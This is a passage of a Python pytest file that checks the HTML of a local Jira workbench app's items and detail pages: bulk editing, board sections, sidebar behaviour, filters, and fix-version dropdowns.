    # One field dropdown, not five separate Apply buttons -- one option
    # per bulk-editable field, each with its own value control (only the
    # one matching the dropdown's current selection is visible at a time).
    assert '<select name="bulk_field" id="bulk-field-select"' in response.text
    for bulk_field, form_field_name in (
        ("status", "status_value"),
        ("priority", "priority_value"),
        ("component", "component_value"),
        ("assignee", "assignee_value"),
        ("fixVersions", "fixversions_value"),
    ):
        assert f'<option value="{bulk_field}">' in response.text
        assert f'name="{form_field_name}"' in response.text
    assert response.text.count('<button type="submit" onclick="return jiraWbBulkConfirm()">Apply</button>') == 1
    assert "jiraWbBulkToggleAll" in response.text
    assert "jiraWbBulkFieldChanged" in response.text


def test_items_page_bulk_edit_bar_hidden_until_a_row_is_selected(tmp_path: Path) -> None:
    # Regression: the bar used to always show ("0 selected" and all five
    # controls) even with nothing checked -- just clutter above the table
    # on every page load. It's still rendered (so jiraWbBulkUpdateCount has
    # something to reveal) but starts hidden via CSS until a row's own
    # checkbox is actually checked.
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert ".bulk-edit-bar {" in response.text
    assert "display: none; flex-wrap: wrap;" in response.text
    assert ".bulk-edit-bar.bulk-edit-bar-visible { display: flex; }" in response.text
    assert "bulk-edit-bar-visible" in response.text  # the class jiraWbBulkUpdateCount toggles on
    bar_start = response.text.index(f'<form id="{BULK_EDIT_FORM_ID}"')
    bar_class_end = response.text.index(">", bar_start)
    assert "bulk-edit-bar-visible" not in response.text[bar_start:bar_class_end]  # not visible on initial render


def test_items_page_bulk_edit_bar_options_include_every_rendered_projects_values(tmp_path: Path) -> None:
    # Two projects visible at once -- the bulk bar's own option lists are
    # the union across both, not just whichever project happened to
    # render first.
    sync_project(
        SyncConfig(project="SAT", component_field="customfield_10071", jira_dir=tmp_path),
        FakeJiraClient(),
        progress=None,
    )
    write_json(
        tmp_path / "components/other-project/PLAT-1/issue.json",
        {"key": "PLAT-1", "fields": {"summary": "A PLAT epic", "issuetype": {"name": "Epic"}, "status": {"name": "Open"}}},
    )
    build_manifest(tmp_path)
    config = WorkbenchConfig(
        projects=(
            ProjectSettings(key="SAT", default=True, component_field="customfield_10071"),
            ProjectSettings(key="PLAT"),
        )
    )
    client = TestClient(create_app(tmp_path, config))

    response = client.get("/")

    bar_start = response.text.index(f'<form id="{BULK_EDIT_FORM_ID}"')
    bar_end = response.text.index("</form>", bar_start)
    bar = response.text[bar_start:bar_end]
    assert "Open" in bar  # SAT's own observed status
    assert "Epic" not in bar  # bulk bar has no Type field at all -- Type isn't one of the bulk-editable fields


def test_items_page_push_button_shown_only_when_something_is_modified(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    clean_response = client.get("/")
    assert 'href="/items/push-review' not in clean_response.text

    set_field(tmp_path, "SAT-1", "summary", "Edited")
    modified_response = client.get("/")
    assert 'href="/items/push-review?' in modified_response.text
    assert "Review &amp; push 1 modified" in modified_response.text


def test_items_page_filters_by_board(tmp_path: Path) -> None:
    write_json(
        tmp_path / "components/helm-chart/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "On board",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "components": [{"name": "helm-chart"}],
            },
        },
    )
    write_json(
        tmp_path / "components/other/SAT-2/issue.json",
        {"key": "SAT-2", "fields": {"summary": "Off board", "issuetype": {"name": "Task"}, "status": {"name": "Open"}}},
    )
    build_manifest(tmp_path)
    _write_board_cache(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/", params={"board": "SAT board"})

    assert "SAT-1" in response.text
    assert "SAT-2" not in response.text


def _write_sections_fixture(tmp_path: Path) -> None:
    write_json(
        tmp_path / "components/helm-chart/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "Backlog item",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "components": [{"name": "helm-chart"}],
            },
        },
    )
    write_json(
        tmp_path / "components/helm-chart/SAT-2/issue.json",
        {
            "key": "SAT-2",
            "fields": {
                "summary": "Active item",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "components": [{"name": "helm-chart"}],
            },
        },
    )
    build_manifest(tmp_path)
    write_json(
        tmp_path / "meta/SAT/boards.json",
        {
            "project": "SAT",
            "boards": [
                {
                    "id": 1,
                    "name": "SAT board",
                    "predicate": {"op": "eq", "field": "component", "value": "helm-chart"},
                    "backlogKeys": ["SAT-1"],
                    "boardKeys": ["SAT-2"],
                }
            ],
        },
    )
    from jira_workbench.db import recompute_board_membership

    recompute_board_membership(tmp_path)


def test_items_page_sections_mode_splits_active_and_backlog(tmp_path: Path) -> None:
    _write_sections_fixture(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/", params={"board": "SAT board"})

    assert response.text.count('class="swimlane-header section-header"') == 2
    assert 'data-scope="active"' in response.text
    assert 'data-scope="backlog"' in response.text
    # Active section is listed first, matching Jira's own backlog view
    # layout (board/sprint section above, backlog below).
    active_header = response.text.index(">Active ")
    backlog_header = response.text.index(">Backlog ")
    sat1 = response.text.index("SAT-1")
    sat2 = response.text.index("SAT-2")
    assert active_header < backlog_header
    assert active_header < sat2 < backlog_header
    assert backlog_header < sat1


def test_items_page_sections_mode_rows_are_draggable(tmp_path: Path) -> None:
    _write_sections_fixture(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/", params={"board": "SAT board"})

    assert 'draggable="true"' in response.text
    assert 'data-key="SAT-1"' in response.text
    assert 'data-key="SAT-2"' in response.text
    assert "function jiraWbDrop" in response.text
    assert "function jiraWbToggleSection" in response.text
    # A drop below a section's last row is sent as a rank-after (after_key), not an empty target.
    assert "after_key: afterKey" in response.text


def test_items_page_sections_mode_suppressed_by_explicit_scope(tmp_path: Path) -> None:
    _write_sections_fixture(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/", params={"board": "SAT board", "board_scope": "active"})

    assert 'class="swimlane-header section-header"' not in response.text
    assert "SAT-2" in response.text
    assert "SAT-1" not in response.text


def test_items_page_sections_mode_suppressed_by_swimlane(tmp_path: Path) -> None:
    _write_sections_fixture(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/", params={"board": "SAT board", "swimlane": "component"})

    assert 'class="swimlane-header section-header"' not in response.text
    assert "jiraWbDrop" not in response.text


def test_items_page_sections_have_a_scoped_plus_each(tmp_path: Path) -> None:
    _write_sections_fixture(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/", params={"board": "SAT board"})

    assert "target_scope=active" in response.text
    assert "target_scope=backlog" in response.text
    assert response.text.count('class="new-issue-fab-small"') == 2
    # The generic bottom "+" FAB is suppressed in sections_mode -- the two
    # per-section "+" buttons already cover creation unambiguously.
    assert 'class="new-issue-fab"' not in response.text


def test_items_page_bottom_fab_shown_outside_sections_mode(tmp_path: Path) -> None:
    _write_sections_fixture(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/")

    assert 'class="new-issue-fab"' in response.text


def test_items_page_local_board_has_no_movable_sections(tmp_path: Path) -> None:
    # Regression (#53 review): a configured local board enabled the
    # Active/Backlog sections, draggable rows and scoped "+" links, but
    # every move fails since only cached Jira boards can be moved on.
    client = _synced_client(tmp_path, _pushable_config())
    add_local_board(tmp_path, "Mine", {}, None)

    response = client.get("/", params={"board": "Mine"})

    assert response.status_code == 200
    assert "SAT-1" in response.text
    assert 'class="swimlane-header section-header"' not in response.text
    assert 'draggable="true" ondragstart' not in response.text
    assert "target_scope=" not in response.text
    assert "jiraWbDrop" not in response.text
    assert 'class="new-issue-fab"' in response.text


def test_items_page_board_dropdown_lists_active_boards(tmp_path: Path) -> None:
    write_json(
        tmp_path / "meta/boards.json",
        {"localBoards": [], "disabledBoardIds": []},
    )
    write_json(
        tmp_path / "meta/SAT/boards.json",
        {"project": "SAT", "boards": [{"id": "1", "name": "SAT board", "supported": True}]},
    )
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert '<option value="SAT board">SAT board</option>' in response.text


def test_save_filter_persists_board_and_board_scope(tmp_path: Path) -> None:
    config_path = tmp_path / "config.toml"
    client = TestClient(create_app(tmp_path, WorkbenchConfig(), config_path))

    response = client.post(
        "/save-filter",
        data={"board": "SAT board", "board_scope": "active"},
        follow_redirects=False,
    )

    assert response.status_code == 303
    from jira_workbench.config import load_config

    saved = load_config(config_path)
    assert saved.view_board == "SAT board"
    assert saved.view_board_scope == "active"


def test_items_page_with_no_query_at_all_uses_config_board_default(tmp_path: Path) -> None:
    write_json(
        tmp_path / "components/helm-chart/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "On board",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "components": [{"name": "helm-chart"}],
            },
        },
    )
    write_json(
        tmp_path / "components/other/SAT-2/issue.json",
        {"key": "SAT-2", "fields": {"summary": "Off board", "issuetype": {"name": "Task"}, "status": {"name": "Open"}}},
    )
    build_manifest(tmp_path)
    _write_board_cache(tmp_path)
    config = WorkbenchConfig(view_board="SAT board")
    client = TestClient(create_app(tmp_path, config))

    response = client.get("/")

    assert "SAT-1" in response.text
    assert "SAT-2" not in response.text


def test_items_page_filter_form_does_not_mention_tui(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert "TUI" not in response.text


def test_nav_links_live_in_the_sidebar_not_a_separate_top_bar(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert "<nav" not in response.text.split("<aside", 1)[0]  # no standalone top nav before the sidebar
    aside = response.text[response.text.index("<aside") : response.text.index("</aside>")]
    assert '<nav class="sidebar-nav">' in aside
    assert '<a href="/" class="active">Items</a>' in aside
    assert '<a href="/meta">Meta</a>' in aside


def test_meta_page_nav_highlights_meta_as_active(tmp_path: Path) -> None:
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/meta")

    aside = response.text[response.text.index("<aside") : response.text.index("</aside>")]
    assert '<a href="/meta" class="active">Meta</a>' in aside
    assert '<a href="/" >Items</a>' in aside or '<a href="/">Items</a>' in aside


def test_meta_page_project_form_is_not_a_nested_form(tmp_path: Path) -> None:
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/meta")

    assert response.text.count("<form") == 1


def test_items_page_matches_any_of_several_checked_statuses(tmp_path: Path) -> None:
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {"key": "SAT-1", "fields": {"summary": "One", "issuetype": {"name": "Task"}, "status": {"name": "Open"}}},
    )
    write_json(
        tmp_path / "components/compA/SAT-2/issue.json",
        {"key": "SAT-2", "fields": {"summary": "Two", "issuetype": {"name": "Task"}, "status": {"name": "Closed"}}},
    )
    write_json(
        tmp_path / "components/compA/SAT-3/issue.json",
        {"key": "SAT-3", "fields": {"summary": "Three", "issuetype": {"name": "Task"}, "status": {"name": "Blocked"}}},
    )
    build_manifest(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/", params=[("status", "Open"), ("status", "Closed"), ("active", "0")])

    assert "SAT-1" in response.text
    assert "SAT-2" in response.text
    assert "SAT-3" not in response.text


def test_items_page_explicit_empty_field_does_not_zero_out_results(tmp_path: Path) -> None:
    # Regression: an explicit but empty query value (e.g. a form submitted
    # with a field left blank) used to arrive as a one-element list
    # containing "", which then matched nothing (no item's component is
    # literally "" -- unset ones are "_unassigned") instead of meaning "no
    # filter on this field".
    client = _synced_client(tmp_path)

    response = client.get("/", params={"component": ""})

    assert "SAT-1" in response.text
    assert "SAT-2" in response.text


def test_items_page_filter_form_has_save_and_reset_actions(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert f'<form method="get" id="{ITEMS_FILTER_FORM_ID}"' in response.text
    assert 'title="Reload the list using the project/status/component/etc. selections above">Apply filters</button>' in (
        response.text
    )
    assert '<button type="submit" formmethod="post" formaction="/save-filter"' in response.text
    assert '<a href="/" class="button-link"' in response.text
    assert ">Reset to saved default filter</a>" in response.text


def test_items_page_filters_offer_values_set_only_by_a_local_shadow(tmp_path: Path) -> None:
    # The index stores un-shadowed values; the Status/Component checklists are built from its
    # counts, so a value that only a local shadow uses must still be offered (and counted under
    # it). The component comes from SAT's own component field (customfield_10071).
    client = _synced_client(tmp_path)
    set_field(tmp_path, "SAT-1", "status", "Blocked")
    set_field(tmp_path, "SAT-2", "customfield_10071", {"value": "Shadow Team"})

    response = client.get("/", params={"active": "0"})

    assert re.search(r'name="status" value="Blocked">\s*Blocked<span class="count">1</span>', response.text)
    assert re.search(r'name="status" value="Open">\s*Open<span class="count">1</span>', response.text)
    assert re.search(r'name="component" value="Shadow Team">\s*Shadow Team<span class="count">1</span>', response.text)


def test_items_page_priority_icon_uses_jira_style_red_chevrons_for_highest(tmp_path: Path) -> None:
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "Urgent",
                "issuetype": {"name": "Bug"},
                "status": {"name": "Open"},
                "priority": {"name": "Highest"},
            },
        },
    )
    build_manifest(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/")

    # SAT isn't registered read-only, so Type/Priority render as the
    # icon-select widget (no title attribute -- the trigger already shows
    # the name as visible text) rather than the read-only icon-cell.
    assert response.text.count('style="color: #EF4444"') >= 2  # Bug (type) and Highest (priority) share this color
    priority_start = response.text.index('name="field" value="priority"')
    assert "Highest" in response.text[priority_start : priority_start + 800]
    type_start = response.text.index('name="field" value="type"')
    assert "Bug" in response.text[type_start : type_start + 800]


def test_items_page_board_and_scope_controls_live_in_the_sidebar(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    sidebar = response.text[response.text.index('<aside class="sidebar">') : response.text.index("</aside>")]
    assert 'name="board"' in sidebar
    assert 'name="board_scope"' in sidebar
    # ...and nowhere else -- moved out of the filter chip row entirely.
    rest = response.text.replace(sidebar, "")
    assert 'name="board"' not in rest
    assert 'name="board_scope"' not in rest


def test_items_page_sidebar_collapses_to_a_thin_strip_via_css_checkbox_hack(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    # The whole sidebar collapses (not just the Board/Scope sub-section) via
    # a CSS-only checkbox+label toggle -- no JavaScript. The checkbox must
    # be a sibling of .layout, not nested inside it, for the ~ selector to
    # reach .sidebar -- checked here against the real <body> markup only
    # (not the <style> block, which mentions "sidebar-collapsed" earlier in
    # the document via its own CSS selector and would otherwise make an
    # index()-based ordering check pass regardless of the actual DOM order).
    body_html = response.text[response.text.index("<body>") :]
    checkbox_tag = '<input type="checkbox" id="sidebar-collapsed">'
    layout_tag = '<div class="layout">'
    assert checkbox_tag in body_html
    assert layout_tag in body_html
    assert body_html.index(checkbox_tag) < body_html.index(layout_tag)
    assert '<label for="sidebar-collapsed" class="sidebar-toggle"' in response.text
    assert "#sidebar-collapsed:checked ~ .layout .sidebar" in response.text


def test_items_page_sidebar_is_css_resizable(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert "resize: horizontal" in response.text


def test_items_page_sidebar_selects_submit_the_filter_form_via_form_attribute(tmp_path: Path) -> None:
    # The sidebar (<aside>) is no longer physically nested inside the
    # filter <form> -- per-row icon-select widgets in the table needed
    # their own independent POST forms, which forced the page off the old
    # single-shared-form design (see page()'s form_wrapped). The sidebar's
    # Board/Scope selects instead use HTML5's form="..." attribute to
    # still submit as part of the filter form despite living outside it.
    client = _synced_client(tmp_path)

    response = client.get("/")

    aside = response.text[response.text.index("<aside") : response.text.index("</aside>")]
    assert f'form="{ITEMS_FILTER_FORM_ID}"' in aside
    assert f'<form method="get" id="{ITEMS_FILTER_FORM_ID}"' in response.text
    # And the sidebar itself is genuinely outside that form's own tags.
    form_start = response.text.index(f'<form method="get" id="{ITEMS_FILTER_FORM_ID}"')
    form_end = response.text.index("</form>", form_start)
    aside_start = response.text.index("<aside")
    assert not (form_start < aside_start < form_end)


def test_items_page_count_shows_filtered_out_of_the_true_unfiltered_total(tmp_path: Path) -> None:
    # Regression: "total" used to be handed the *filtered* count a second
    # time, so the summary line always read "N of N" no matter how
    # narrowing the filter was -- it should read filtered-count of the
    # real, unfiltered total synced locally.
    client = _synced_client(tmp_path)

    response = client.get("/", params={"component": "API Team"})

    assert "1 of 2 synced items match the current filter." in response.text


def test_items_page_active_only_checkbox_has_an_explanatory_tooltip(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert "title=\"Hide issues whose status is Done/Closed (anything Jira categorizes as a 'done' status)\"" in (
        response.text
    )


def test_items_page_board_and_scope_selects_submit_on_change(tmp_path: Path) -> None:
    # Unlike the checkbox filter fields (where you usually tick several
    # values before applying), a single-value dropdown should take effect
    # immediately -- otherwise changing it silently does nothing until you
    # separately click "Apply filters", which reads as broken.
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert (
        f'<select name="board" id="sidebar-board" form="{ITEMS_FILTER_FORM_ID}" onchange="this.form.submit()">'
        in response.text
    )
    assert (
        f'<select name="board_scope" id="sidebar-board-scope" form="{ITEMS_FILTER_FORM_ID}" onchange="this.form.submit()">'
        in response.text
    )


def test_items_page_field_clear_link_only_shows_when_that_field_has_a_selection(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    unfiltered = client.get("/")
    filtered = client.get("/", params={"component": "API Team"})

    assert "Clear component" not in unfiltered.text
    assert "Clear component" in filtered.text
    # Every other (unselected) field's clear link is still absent.
    assert "Clear project" not in filtered.text
    assert "Clear status" not in filtered.text


def test_items_page_clear_field_link_preserves_other_selected_filters(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/", params={"component": "API Team", "pattern": "SAT", "sort": "priority", "dir": "desc"})

    clear_component_href = re.search(r'<a href="([^"]*)" class="clear-field-link">Clear component</a>', response.text)
    assert clear_component_href is not None
    href = html.unescape(clear_component_href.group(1))
    assert "component=" not in href
    assert "pattern=SAT" in href
    assert "sort=priority" in href
    assert "dir=desc" in href


def test_items_page_clear_all_filters_drops_everything_but_keeps_sort(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get(
        "/", params={"component": "API Team", "pattern": "SAT", "active": "1", "sort": "priority", "dir": "desc"}
    )

    clear_all_href = re.search(r'<a href="([^"]*)" class="button-link" title="Remove every filter[^"]*">', response.text)
    assert clear_all_href is not None
    href = html.unescape(clear_all_href.group(1))
    assert "component=" not in href
    assert "pattern=" not in href
    assert "active=" not in href
    assert "sort=priority" in href
    assert "dir=desc" in href


def _fix_version_checklist(response_text: str) -> str:
    # Anchored on the checklist's own <summary> tag specifically -- a bare
    # substring search for "Fix version" can also match the sidebar's
    # Swimlane <select> (one of its options is literally "Version") or a
    # sort-header link, both of which appear earlier in the document.
    start = response_text.index("<summary>Fix version")
    return response_text[start : response_text.index("</details>", start)]


def _field_checklist(response_text: str, field_label: str) -> str:
    # Anchored on <summary>, not a bare ">{label}<" search -- the sidebar's
    # Swimlane <select> has options literally named "Component"/"Board",
    # which appear earlier in the document than the real filter checklist.
    start = response_text.index(f"<summary>{field_label}")
    return response_text[start : response_text.index("</details>", start)]


def _write_versions_cache(tmp_path: Path, project: str, versions: list[dict]) -> None:
    write_json(tmp_path / f"meta/{project}/versions.json", {"project": project, "versions": versions})


def test_items_page_fix_version_options_scoped_to_selected_project(tmp_path: Path) -> None:
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "SAT one",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "fixVersions": [{"name": "sat-1.0"}],
            },
        },
    )
    write_json(
        tmp_path / "components/compB/PLAT-1/issue.json",
        {
            "key": "PLAT-1",
            "fields": {
                "summary": "PLAT one",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "fixVersions": [{"name": "plat-2.0"}],
            },
        },
    )
    build_manifest(tmp_path)
    _write_versions_cache(tmp_path, "SAT", [{"id": "1", "name": "sat-1.0", "released": False, "archived": False}])
    _write_versions_cache(tmp_path, "PLAT", [{"id": "2", "name": "plat-2.0", "released": False, "archived": False}])
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    unscoped = _fix_version_checklist(client.get("/").text)
    assert "sat-1.0" in unscoped
    assert "plat-2.0" in unscoped

    scoped = _fix_version_checklist(client.get("/", params={"project": "SAT"}).text)
    assert "sat-1.0" in scoped
    assert "plat-2.0" not in scoped


def test_items_page_fix_version_edit_widget_is_a_clickable_dropdown(tmp_path: Path) -> None:
    # Regression: the edit widget used to be a free-text input with an
    # autocomplete <datalist> -- its transparent border made it look like
    # plain static text rather than something interactive, and a value
    # only ever surfaced if you already knew to type it. A real dropdown
    # lists every known version (including ones with zero issues so far --
    # fix_version_groups_for already sourced those correctly) as a
    # browsable, clickable option -- no checkbox (misleading: it suggested
    # you had to hit that exact target rather than the whole row), just a
    # checkmark on whichever option is currently selected.
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "SAT one",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "fixVersions": [{"name": "kube 1.3.0"}],
            },
        },
    )
    build_manifest(tmp_path)
    _write_versions_cache(
        tmp_path,
        "SAT",
        [
            {"id": "1", "name": "kube 1.3.0", "released": False, "archived": False},
            {"id": "2", "name": "kube 1.4.0", "released": False, "archived": False},
        ],
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/")

    widget_start = response.text.index('name="field" value="fixVersions"')
    widget = response.text[widget_start : widget_start + 1000]
    # The option rows themselves are deduped into a shared <template>
    # (see ensure_pill_template) -- never "selected" there, since the same
    # template is cloned into every row regardless of that row's own
    # values; jiraWbPillPopulate applies the .selected class (a checkmark,
    # see CSS) at open time from the widget's own data-current attribute
    # instead (see _icon_select_current_values).
    options_html = _icon_select_template_content(response.text, widget)
    assert 'data-value="kube 1.3.0"' in options_html
    assert 'data-value="kube 1.4.0"' in options_html
    assert 'onclick="jiraWbPillMultiToggle(this)"' in options_html
    assert "checkbox" not in options_html
    assert "selected" not in options_html
    assert "datalist" not in widget
    assert _icon_select_current_values(widget) == ["kube 1.3.0"]
    # version_options() prepends "(none)" as a real, selectable value for
    # the single-select widgets it was originally built for -- here,
    # leaving every real version unselected already means "no fix version",
    # so a literal "(none)" option would be redundant (or contradictory if
    # selected alongside a real one).
    assert 'data-value="(none)"' not in options_html


def test_icon_select_trigger_shows_a_dropdown_caret_like_a_native_select(tmp_path: Path) -> None:
    # Regression: the custom icon-select widget (Type/Priority/Assignee/
    # Fix Version) had no visual indicator that it opens a dropdown at
    # all, unlike Status/Component's native <select>, which always shows
    # its own arrow. The compact Items-list variant (Type/Priority/
    # Assignee) deliberately keeps it off -- there's no room, and it
    # would read as clutter on an icon-only trigger.
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert ".icon-select-trigger::after" in response.text
    assert ".icon-select-cell .icon-select-trigger::after { display: none; }" in response.text


def test_items_page_fix_version_dropdown_is_not_clipped_by_the_row(tmp_path: Path) -> None:
    # Regression: Fix Version's checkbox dropdown lives in a
    # .pill-select-row-cell (it needs the wider, roomier trigger those get,
    # not the compact .pill-select-cell one Type/Priority/Assignee use) --
    # but the blanket "clip a td's overflow" rule has a `:has(.pill-select-menu)`
    # escape hatch precisely so any open dropdown, in either cell kind,
    # isn't clipped at the row's edge, looking like it vanished behind the
    # row below.
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert ":not(:has(.pill-select-menu)) { overflow: hidden; }" in response.text


def test_item_detail_page_fix_version_edit_widget_keeps_every_current_value_checked(tmp_path: Path) -> None:
    # Regression: the Detail page's own fixVersions widget used to be a
    # single <select> -- editable_field_value comma-joins ALL of an
    # issue's fix versions into one string, which never matches any single
    # <option>, so a genuinely multi-valued issue showed nothing selected
    # and the next save would have silently collapsed it down to one.
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "SAT one",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "fixVersions": [{"name": "kube 1.3.0"}, {"name": "kube 1.4.0"}],
            },
        },
    )
    build_manifest(tmp_path)
    _write_versions_cache(
        tmp_path,
        "SAT",
        [
            {"id": "1", "name": "kube 1.3.0", "released": False, "archived": False},
            {"id": "2", "name": "kube 1.4.0", "released": False, "archived": False},
        ],
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/items/SAT-1")

    widget_start = response.text.index('name="field" value="fixVersions"')
    widget = response.text[widget_start : widget_start + 1000]
    assert set(_icon_select_current_values(widget)) == {"kube 1.3.0", "kube 1.4.0"}
    assert "kube 1.3.0" in widget and "kube 1.4.0" in widget  # both shown as their own removable pill


def test_item_detail_page_fix_version_widget_matches_the_items_list_grouping(tmp_path: Path) -> None:
    # The Detail page's own fixVersions editor uses the exact same
    # fix_version_groups() the Items list's own fixVersion widget does --
    # same Released/Unreleased grouping, same archived exclusion -- rather
    # than the two pages showing different option sets via two different
    # mechanisms.
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "SAT one",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "fixVersions": [{"name": "kube 1.2.0"}],
            },
        },
    )
    build_manifest(tmp_path)
    _write_versions_cache(
        tmp_path,
        "SAT",
        [
            {"id": "1", "name": "kube 1.2.0", "released": True, "archived": False},
            {"id": "2", "name": "kube 1.3.0", "released": False, "archived": False},
            {"id": "3", "name": "kube-old", "released": True, "archived": True},
        ],
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/items/SAT-1")

    widget_start = response.text.index('name="field" value="fixVersions"')
    widget = response.text[widget_start : widget_start + 1000]
    options_html = _icon_select_template_content(response.text, widget)
    released_idx = options_html.index("Released")
    unreleased_idx = options_html.index("Unreleased")
    assert released_idx < options_html.index("kube 1.2.0") < unreleased_idx
    assert unreleased_idx < options_html.index("kube 1.3.0")
    assert "kube-old" not in options_html  # archived, excluded even though released


def test_items_page_fix_version_hides_released_and_archived_by_default(tmp_path: Path) -> None:
    # Each version under test needs its own item -- the checklist only
    # ever lists versions actually assigned to a currently-synced item, so
    # a version with no item behind it is vacuously "hidden" either way.
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "unreleased item",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "fixVersions": [{"name": "sat-unreleased"}],
            },
        },
    )
    write_json(
        tmp_path / "components/compA/SAT-2/issue.json",
        {
            "key": "SAT-2",
            "fields": {
                "summary": "released item",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "fixVersions": [{"name": "sat-released"}],
            },
        },
    )
    write_json(
        tmp_path / "components/compA/SAT-3/issue.json",
        {
            "key": "SAT-3",
            "fields": {
                "summary": "archived item",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "fixVersions": [{"name": "sat-archived"}],
            },
        },
    )
    build_manifest(tmp_path)
    _write_versions_cache(
        tmp_path,
        "SAT",
        [
            {"id": "1", "name": "sat-unreleased", "released": False, "archived": False},
            {"id": "2", "name": "sat-released", "released": True, "archived": False},
            {"id": "3", "name": "sat-archived", "released": False, "archived": True},
        ],
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    checklist = _fix_version_checklist(client.get("/", params={"project": "SAT"}).text)

    assert "sat-unreleased" in checklist
    assert "sat-released" not in checklist
    assert "sat-archived" not in checklist


def test_items_page_fix_version_named__archived_is_hidden_even_though_not_flagged(tmp_path: Path) -> None:
    # A version literally named "_archived" is treated as archived
    # everywhere (see is_archived_version) even when Jira's own flag on it
    # is False -- a local convention for marking something archived
    # without needing (or being able) to flip the real Jira flag.
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "tagged with the _archived version",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "fixVersions": [{"name": "_archived"}],
            },
        },
    )
    build_manifest(tmp_path)
    _write_versions_cache(tmp_path, "SAT", [{"id": "1", "name": "_archived", "released": False, "archived": False}])
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    checklist = _fix_version_checklist(client.get("/", params={"project": "SAT", "show_released": "1"}).text)
    assert "_archived" not in checklist

    # The item itself is hidden by default too, same as any other item
    # tagged with a genuinely archived version (see is_archived_item).
    hidden = client.get("/", params={"project": "SAT"})
    assert "SAT-1" not in hidden.text
    revealed = client.get("/", params={"project": "SAT", "show_archived": "1"})
    assert "SAT-1" in revealed.text


def test_items_page_show_released_toggle_reveals_released_but_never_archived(tmp_path: Path) -> None:
    # The checklist only ever lists versions actually assigned to a
    # currently-synced item (it's a filter over what's here, not a full
    # catalog picker) -- so each version under test needs its own item.
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "unreleased item",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "fixVersions": [{"name": "sat-unreleased"}],
            },
        },
    )
    write_json(
        tmp_path / "components/compA/SAT-2/issue.json",
        {
            "key": "SAT-2",
            "fields": {
                "summary": "released item",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "fixVersions": [{"name": "sat-released"}],
            },
        },
    )
    write_json(
        tmp_path / "components/compA/SAT-3/issue.json",
        {
            "key": "SAT-3",
            "fields": {
                "summary": "archived item",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
